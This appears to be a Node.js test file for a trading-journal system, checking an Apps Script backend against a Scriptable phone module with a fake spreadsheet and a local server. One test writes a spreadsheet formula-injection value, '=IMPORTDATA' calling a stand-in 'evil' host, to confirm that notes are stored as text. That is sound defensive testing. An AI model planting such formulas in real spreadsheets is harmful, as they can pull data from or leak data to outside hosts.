// Runs Code.gs (the Apps Script) and Journal.js (the Scriptable module) against each other on this PC:
//   node journal/test-journal.js
// Code.gs runs against an in-memory spreadsheet; Journal.js runs against stand-ins for Scriptable's Request,
// Keychain, FileManager and Alert, talking to a real local HTTP server in front of doPost. It proves the contract
// between the two files. It does not prove Apps Script's redirects or Scriptable on a real phone.
const fs = require("fs"), path = require("path"), http = require("http"), vm = require("vm"), assert = require("assert")

// ---------- fake spreadsheet ----------
const colNum = s => s.split("").reduce((n, c) => n * 26 + c.charCodeAt(0) - 64, 0)
function a1(ref) { const m = /^([A-Z]+)(\d+)(?::([A-Z]+)(\d+))?$/.exec(ref); const c1 = colNum(m[1]), r1 = +m[2]; return [r1, c1, (m[4] ? +m[4] : r1) - r1 + 1, (m[3] ? colNum(m[3]) : c1) - c1 + 1] }
class Sheet {
  constructor() { this.v = {}; this.fmt = {} }
  getRange(r, c, nr, nc) {
    if (typeof r === "string") [r, c, nr, nc] = a1(r)
    nr = nr || 1; nc = nc || 1
    const s = this, cells = []
    for (let i = 0; i < nr; i++) for (let j = 0; j < nc; j++) cells.push([r + i, c + j])
    const get = (f) => Array.from({ length: nr }, (_, i) => Array.from({ length: nc }, (_, j) => f(s.v[`${r + i},${c + j}`])))
    return {
      getValues: () => get(x => x === undefined ? "" : x), getDisplayValues: () => get(x => x === undefined ? "" : String(x)),
      getValue: () => { const x = s.v[`${r},${c}`]; return x === undefined ? "" : x },
      setValue: x => { if (nr * nc !== 1) throw new Error("setValue on many cells"); s.v[`${r},${c}`] = x },
      setNumberFormat: f => cells.forEach(([a, b]) => { s.fmt[`${a},${b}`] = f }),
    }
  }
}
const book = { "Our Journal": new Sheet(), "Our Summary": new Sheet() }
const S = book["Our Summary"]
;[["A23", "No setup"], ["A24", "Breakout"], ["A36", "None"], ["A37", "Moved stop"], ["A49", "Calm"], ["A50", "FOMO"], ["A62", "Target hit"], ["A63", "Stop hit"],
  ["A5", "Opening capital"], ["B5", "20,000.00"], ["A6", "Closed trades"], ["B6", "1"], ["D5", "Win rate"], ["E5", "100.00%"]].forEach(([r, x]) => { const [rr, cc] = a1(r); S.v[`${rr},${cc}`] = x })

const props = { TOKEN: "t0ken-abc", MODE: "test" }
const sandbox = {
  SpreadsheetApp: { getActive: () => ({ getSheetByName: n => book[n], getSpreadsheetTimeZone: () => "Asia/Kolkata" }) },
  Utilities: { parseDate: (s) => new Date(s + "T00:00:00") },
  PropertiesService: { getScriptProperties: () => ({ getProperty: k => props[k] }) },
  LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
  ContentService: { MimeType: { JSON: "json" }, createTextOutput: t => ({ text: t, setMimeType() { return this } }) },
}
vm.createContext(sandbox)
vm.runInContext(fs.readFileSync(path.join(__dirname, "Code.gs"), "utf8") + "\nthis.doPost = doPost; this.doGet = doGet", sandbox)

// ---------- local server in front of doPost ----------
let up = true
const server = http.createServer((req, res) => {
  let body = ""
  req.on("data", d => body += d)
  req.on("end", () => { res.setHeader("Content-Type", "application/json"); res.end(sandbox.doPost({ postData: { contents: body } }).text) })
})

// ---------- Scriptable stand-ins ----------
const files = new Map(), keychain = new Map(), ui = []
const fmStub = { documentsDirectory: () => "/docs", joinPath: (a, b) => a + "/" + b, fileExists: p => files.has(p), readString: p => files.get(p), writeString: (p, s) => files.set(p, s) }
class Request {
  constructor(url) { this.url = url; this.method = "GET"; this.headers = {}; this.body = null; this.timeoutInterval = 10 }
  async loadString() { const r = await fetch(this.url, { method: this.method, headers: this.headers, body: this.body, signal: AbortSignal.timeout(this.timeoutInterval * 1000) }); return r.text() }
}
class Alert { // answers come from the `ui` script: { button, fields } for alerts, { choose } for sheets
  constructor() { this.actions = [] }
  addAction(t) { this.actions.push(t) } addCancelAction() {} addTextField() {} addSecureTextField() {}
  textFieldValue(i) { return this.vals[i] }
  async presentAlert() { const r = ui.shift(); assert(r, "unexpected alert: " + this.title); this.vals = r.fields || []; return r.button }
  async presentSheet() { const r = ui.shift(); assert(r, "unexpected sheet: " + this.title); return r.choose === null ? -1 : this.actions.indexOf(r.choose) }
  async present() {}
}
const code = fs.readFileSync(path.join(__dirname, "..", "Journal.js"), "utf8")
const mod = { exports: {} }
new Function("module", "exports", "FileManager", "Keychain", "Request", "Alert", code)(mod, mod.exports,
  { local: () => fmStub },
  { contains: k => keychain.has(k), get: k => keychain.get(k), set: (k, v) => keychain.set(k, v) }, Request, Alert)
const J = mod.exports

// ---------- helpers ----------
const post = async (body) => (await (await fetch(url, { method: "POST", body: JSON.stringify(body) })).json())
const order = (id, side, qty, px, time, sym = "RELIANCE26DECFUT", product = "NRML") => ({ order_id: id, time, status: "COMPLETE", filled_quantity: qty, average_price: px, params: { exchange: "NFO", tradingsymbol: sym, transaction_type: side, product } })
const row = n => (c) => book["Our Journal"].v[`${n},${c}`]
let url, passed = 0
const t = async (name, fn) => { try { await fn(); passed++; console.log("ok   " + name) } catch (e) { console.log("FAIL " + name + "\n     " + (e.stack || e).split("\n").slice(0, 4).join("\n     ")); process.exitCode = 1 } }

;(async () => {
  await new Promise(r => server.listen(0, "127.0.0.1", r))
  url = `http://127.0.0.1:${server.address().port}/exec`
  keychain.set("wk.journal.url.sandbox", url); keychain.set("wk.journal.token.sandbox", "t0ken-abc")
  const ch = "sandbox"
  const good = { token: "t0ken-abc", mock: true }

  await t("API refuses a wrong token", async () => assert.strictEqual((await post({ token: "nope", mock: true, action: "ping" })).error, "unauthorized"))
  await t("API refuses real data on a test journal, and mock data on a live one", async () => {
    assert.match((await post({ token: "t0ken-abc", mock: false, action: "ping" })).error, /refusing real data/)
    props.MODE = "live"; assert.match((await post({ ...good, action: "ping" })).error, /refusing mock data/); props.MODE = "test"
  })
  await t("API rejects bad keys, unknown fields and a new trade with missing fields", async () => {
    assert.strictEqual((await post({ ...good, action: "upsert", key: "x y", fields: {} })).error, "bad trade key")
    assert.match((await post({ ...good, action: "upsert", key: "MOCK-1", fields: { colour: "red" } })).error, /unknown field colour/)
    assert.match((await post({ ...good, action: "upsert", key: "MOCK-1", fields: { ticker: "X" } })).error, /new trade needs/)
  })
  await t("API rejects values outside the sheet's dropdown lists", async () => {
    const r = await post({ ...good, action: "upsert", key: "MOCK-9@t", fields: { side: "LONG", ticker: "X", entry_date: "2026-12-01", entry_price: 1, quantity: 1, setup: "Made up" } })
    assert.match(r.error, /setup must be one of/)
    assert.strictEqual(book["Our Journal"].v["5,26"], undefined, "a refused trade must not leave a row")
  })

  await t("ingest: open then close becomes two journal events, in order, with notes still needed", async () => {
    J.ingest(ch, [order("MOCK-000001", "BUY", 500, 2484.2, "2026-12-01T09:30:00.000Z"), order("MOCK-000002", "SELL", 500, 2510.7, "2026-12-03T10:00:00.000Z")])
    const st = J._test.load(ch)
    assert.strictEqual(st.queue.length, 1, "entry and exit share one key, so one queue item")
    assert.deepStrictEqual(Object.keys(st.queue[0].fields).sort(), ["currency", "entry_date", "entry_price", "exchange", "exit_date", "exit_order_id", "exit_price", "quantity", "side", "ticker"])
    assert.strictEqual(st.need.length, 2)
    assert.strictEqual(J.pending(ch).need, 2)
    assert.match(J.statusLine(ch), /2 need a note/)
  })
  await t("ingest twice does not duplicate", async () => {
    J.ingest(ch, [order("MOCK-000001", "BUY", 500, 2484.2, "2026-12-01T09:30:00.000Z")])
    assert.strictEqual(J._test.load(ch).need.length, 2)
  })
  await t("flush writes the whole trade into the sheet; a second flush changes nothing", async () => {
    const r = await J.flush(ch, { mock: true })
    assert.deepStrictEqual([r.ok, r.sent, r.left], [true, 1, 0])
    const g = row(5)
    assert.deepStrictEqual([g(3), g(4), g(5), g(6), g(8), g(9)], ["LONG", "NFO", "INR", "RELIANCE26DECFUT", 2484.2, 500])
    assert.ok(g(7) instanceof Date && g(18) === 2510.7)
    assert.ok(/^MOCK-000001@/.test(g(26)) && /^MOCK-000002@/.test(g(27)))
    const before = JSON.stringify(book["Our Journal"].v)
    assert.deepStrictEqual((await J.flush(ch, { mock: true })).sent, 0) // nothing queued: nothing sent
    assert.strictEqual(JSON.stringify(book["Our Journal"].v), before)
  })
  await t("re-sending the same trade reuses its row", async () => {
    const key = row(5)(26)
    const r = await post({ ...good, action: "upsert", key, fields: { entry_price: 2484.2 } })
    assert.deepStrictEqual([r.ok, r.row, r.created], [true, 5, false])
  })
  await t("notes: spoken text, stop, target, pickers and exit answers reach the right columns", async () => {
    ui.push({ button: 0, fields: ["Breaking out of a 3 week range, volume up", "2450", "2560"] }, { choose: "Breakout" }, { choose: "A" }, { choose: "Calm" })
    ui.push({ button: 0, fields: ["Hit the target, felt fine", "Wait for the close next time"] }, { choose: "Target hit" }, { choose: "Yes" }, { choose: "None" })
    await J.afterOrder(ch, { mock: true })
    const g = row(5)
    assert.deepStrictEqual([g(15), g(10), g(11), g(12), g(13), g(14)], ["Breaking out of a 3 week range, volume up", 2450, 2560, "Breakout", "A", "Calm"])
    assert.deepStrictEqual([g(23), g(24), g(20), g(21), g(22)], ["Hit the target, felt fine", "Wait for the close next time", "Target hit", "Yes", "None"])
    assert.strictEqual(J.pending(ch).need, 0)
    assert.strictEqual(J.pending(ch).queued, 0)
  })
  await t("a note that starts with = is stored as text, never a formula", async () => {
    const key = row(5)(26)
    await post({ ...good, action: "upsert", key, fields: { entry_note: "=IMPORTDATA(\"http://evil\")" } })
    assert.strictEqual(book["Our Journal"].fmt["5,15"], "@")
    assert.strictEqual(row(5)(15), "=IMPORTDATA(\"http://evil\")")
  })
  await t("skipping a note keeps the trade on the needs-a-note list and still sends the trade", async () => {
    J.ingest(ch, [order("MOCK-000003", "SELL", 200, 7000, "2026-12-04T09:00:00.000Z", "GOLDM26DECFUT", "NRML")])
    ui.push({ button: -1 })
    const r = await J.afterOrder(ch, { mock: true })
    assert.strictEqual(r.sent, 1)
    assert.strictEqual(J.pending(ch).need, 1)
    assert.strictEqual(row(6)(3), "SHORT")
  })
  await t("an add-on, a partial close and a reversal are skipped, not journaled", async () => {
    const before = J.pending(ch).skipped
    J.ingest(ch, [order("MOCK-000004", "SELL", 100, 7001, "2026-12-05T09:00:00.000Z", "GOLDM26DECFUT"), order("MOCK-000005", "BUY", 100, 6990, "2026-12-05T09:05:00.000Z", "GOLDM26DECFUT"), order("MOCK-000006", "BUY", 500, 6980, "2026-12-05T09:10:00.000Z", "GOLDM26DECFUT")])
    assert.strictEqual(J.pending(ch).skipped - before, 3)
    assert.strictEqual(J.pending(ch).queued, 0)
  })
  await t("offline: nothing is lost, and it sends when the connection returns", async () => {
    J.ingest(ch, [order("MOCK-000007", "BUY", 1, 100, "2026-12-06T09:00:00.000Z", "NIFTY26DECFUT")])
    await new Promise(r => server.close(r)); up = false
    const r = await J.flush(ch, { mock: true, timeout: 2 })
    assert.deepStrictEqual([r.ok, r.sent, r.left], [false, 0, 1])
    await new Promise(r => server.listen(+url.split(":")[2].split("/")[0], "127.0.0.1", r))
    const r2 = await J.flush(ch, { mock: true })
    assert.deepStrictEqual([r2.ok, r2.sent, r2.left], [true, 1, 0])
    assert.strictEqual(row(7)(6), "NIFTY26DECFUT")
  })
  await t("a refused item moves to the refused list and does not block the queue", async () => {
    const st = J._test.load(ch)
    J._test.enqueue(st, "MOCK-000008@2026-12-07T09:00:00", { side: "LONG", ticker: "A", entry_date: "2026-12-07", entry_price: 1, quantity: 1, setup: "Made up" })
    J._test.enqueue(st, "MOCK-000009@2026-12-07T09:01:00", { side: "LONG", ticker: "B", entry_date: "2026-12-07", entry_price: 2, quantity: 1 })
    files.set("/docs/journal-sandbox.json", JSON.stringify(st))
    const r = await J.flush(ch, { mock: true })
    assert.deepStrictEqual([r.ok, r.sent], [true, 1])
    assert.strictEqual(J.pending(ch).rejected, 1)
    assert.strictEqual(row(8)(6), "B")
  })
  await t("lists come from Our Summary", async () => {
    const L = await J._test.lists(ch, J._test.load(ch), 3)
    assert.deepStrictEqual(L.setup, ["No setup", "Breakout"])
    assert.deepStrictEqual(L.emotion, ["Calm", "FOMO"])
  })
  await t("not set up: ingest still works and flush says so", async () => {
    const r = await J.flush("stable", { mock: true })
    assert.strictEqual(r.ok, false); assert.match(r.error, /not set up/)
  })

  server.close()
  console.log(`\n${passed} passed${process.exitCode ? ", some FAILED" : ""}`)
})()
